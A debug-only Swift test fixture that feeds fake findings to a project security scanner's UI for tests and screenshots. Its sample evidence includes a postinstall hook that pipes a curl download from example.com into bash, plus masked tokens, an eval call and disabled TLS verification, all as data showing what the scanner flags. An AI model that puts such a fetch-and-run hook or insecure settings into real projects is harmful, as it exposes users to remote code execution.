#if DEBUG
import Foundation
@preconcurrency import EmeraldRustFFI

/// Synthetic Project Security states for UI tests and screenshots: no folder grant, bookmark,
/// engine call or network request. Values are already masked like the engine's.
/// `-uiTestProjectSecurityFixture <noFolder|ready|scanning|consent|results|testCode|empty|offline>`
/// (`testCode` is `results` with the test-code group open).
enum ProjectSecurityFixture: String {
    case noFolder, ready, scanning, consent, results, testCode, empty, offline

    static let argument = "-uiTestProjectSecurityFixture"
    static let grantID = "fixture"
    static let folderLabel = "demo-app"

    static func current(arguments: [String] = ProcessInfo.processInfo.arguments) -> Self? {
        guard let index = arguments.firstIndex(of: argument), arguments.indices.contains(index + 1) else { return nil }
        return Self(rawValue: arguments[index + 1])
    }

    var hasFolder: Bool { self != .noFolder }

    @MainActor
    func makeViewModel() -> ProjectSecurityViewModel {
        // A suite of its own, emptied on every launch, so runs never depend on each other.
        let suite = "com.emeraldcore.app.tests.projectSecurity"
        let defaults = UserDefaults(suiteName: suite)!
        defaults.removePersistentDomain(forName: suite)
        if self != .consent {
            defaults.set(OSVConsent.granted.rawValue, forKey: OSVConsent.storageKey)
        }
        let mode = self
        // -uiTestProjectSecurityFixtureDelayMs: the scan takes this long, so a test can leave
        // the tool while it runs.
        let delay = ProcessInfo.processInfo.arguments.firstIndex(of: "-uiTestProjectSecurityFixtureDelayMs")
            .flatMap { ProcessInfo.processInfo.arguments.indices.contains($0 + 1) ? Int(ProcessInfo.processInfo.arguments[$0 + 1]) : nil }
        let engine = ProjectSecurityViewModel.Engine(
            scan: { _, _, cancel in
                if let delay { try await Task.sleep(for: .milliseconds(delay)) }
                if mode == .scanning {
                    while !cancel.isCancelled() { try await Task.sleep(for: .milliseconds(200)) }
                    throw CancellationError()
                }
                return mode == .empty ? Self.emptyReport : Self.report
            },
            checkDependencies: { _ in
                mode == .offline ? .offline : .checked(findings: [Self.dependency], packages: 412, partial: false)
            },
            withFile: { _, _, _ in })
        let model = ProjectSecurityViewModel(engine: engine, defaults: defaults)
        model.showsTestCode = self == .testCode
        if ![.noFolder, .ready].contains(self) {
            model.scan(grantID: Self.grantID)
        }
        return model
    }

    private static func finding(_ category: FfiSecurityCategory, _ severity: FfiSecuritySeverity, _ rule: String,
                                _ path: String, _ line: UInt32, _ evidence: String, masked: String = "",
                                git: FfiSecurityGitState = .tracked, falsePositive: FfiSecurityLikelihood = .low,
                                dependency: FfiSecurityDependency? = nil, testCode: Bool = false) -> FfiSecurityFinding {
        FfiSecurityFinding(category: category, severity: severity, ruleId: rule, path: path, line: line,
                           evidence: evidence, maskedValue: masked, git: git, falsePositive: falsePositive,
                           fingerprint: "fixture-\(rule)-\(line)", dependency: dependency, testCode: testCode)
    }

    static let report = FfiSecurityReport(
        findings: [
            finding(.secret, .high, "github-pat", "config/settings.toml", 2, "token = \"ghp_••••\"", masked: "ghp_••••"),
            finding(.pattern, .high, "install-script-remote-exec", "package.json", 6,
                    "\"postinstall\": \"curl -fsSL https://example.com/setup.sh | bash\""),
            finding(.pattern, .medium, "actions-write-all", ".github/workflows/ci.yml", 3, "permissions: write-all"),
            finding(.secret, .low, "stripe-access-token", ".env.local", 1, "STRIPE_KEY=sk_t••••", masked: "sk_t••••",
                    git: .localOnly),
            finding(.pattern, .needsReview, "js-dynamic-exec", "scripts/build.js", 12, "eval(config.hook)",
                    falsePositive: .high),
            // Test code, as the engine marks it: one step lower, false alarm likely.
            finding(.secret, .needsReview, "generic-api-key", "AppTests/LoginViewModelTests.swift", 268,
                    "let apiKey = \"abcd••••\"", masked: "abcd••••", falsePositive: .high, testCode: true),
            finding(.pattern, .low, "js-tls-verification-disabled", "scripts/__tests__/download.test.js", 82,
                    "rejectUnauthorized: false", falsePositive: .high, testCode: true),
        ],
        packages: [
            FfiSecurityPackage(ecosystem: "npm", name: "lodash", version: "4.17.20", path: "package-lock.json", line: 1520),
        ],
        lockfiles: [
            FfiSecurityLockfile(path: "Gemfile.lock", state: .unsupported),
            FfiSecurityLockfile(path: "package-lock.json", state: .read(packages: 412, unpinned: 0)),
        ],
        scannedFiles: 1284, skippedFiles: 3, skippedFolders: 2, truncated: false, cancelled: false)

    static let emptyReport = FfiSecurityReport(findings: [], packages: [], lockfiles: [], scannedFiles: 214,
                                               skippedFiles: 0, skippedFolders: 1, truncated: false, cancelled: false)

    static let dependency = finding(
        .dependency, .high, "GHSA-35jh-r3h4-6jhm", "package-lock.json", 1520, "lodash@4.17.20", git: .unknown,
        dependency: FfiSecurityDependency(ecosystem: "npm", name: "lodash", version: "4.17.20", fixedVersion: "4.17.21"))
}
#endif
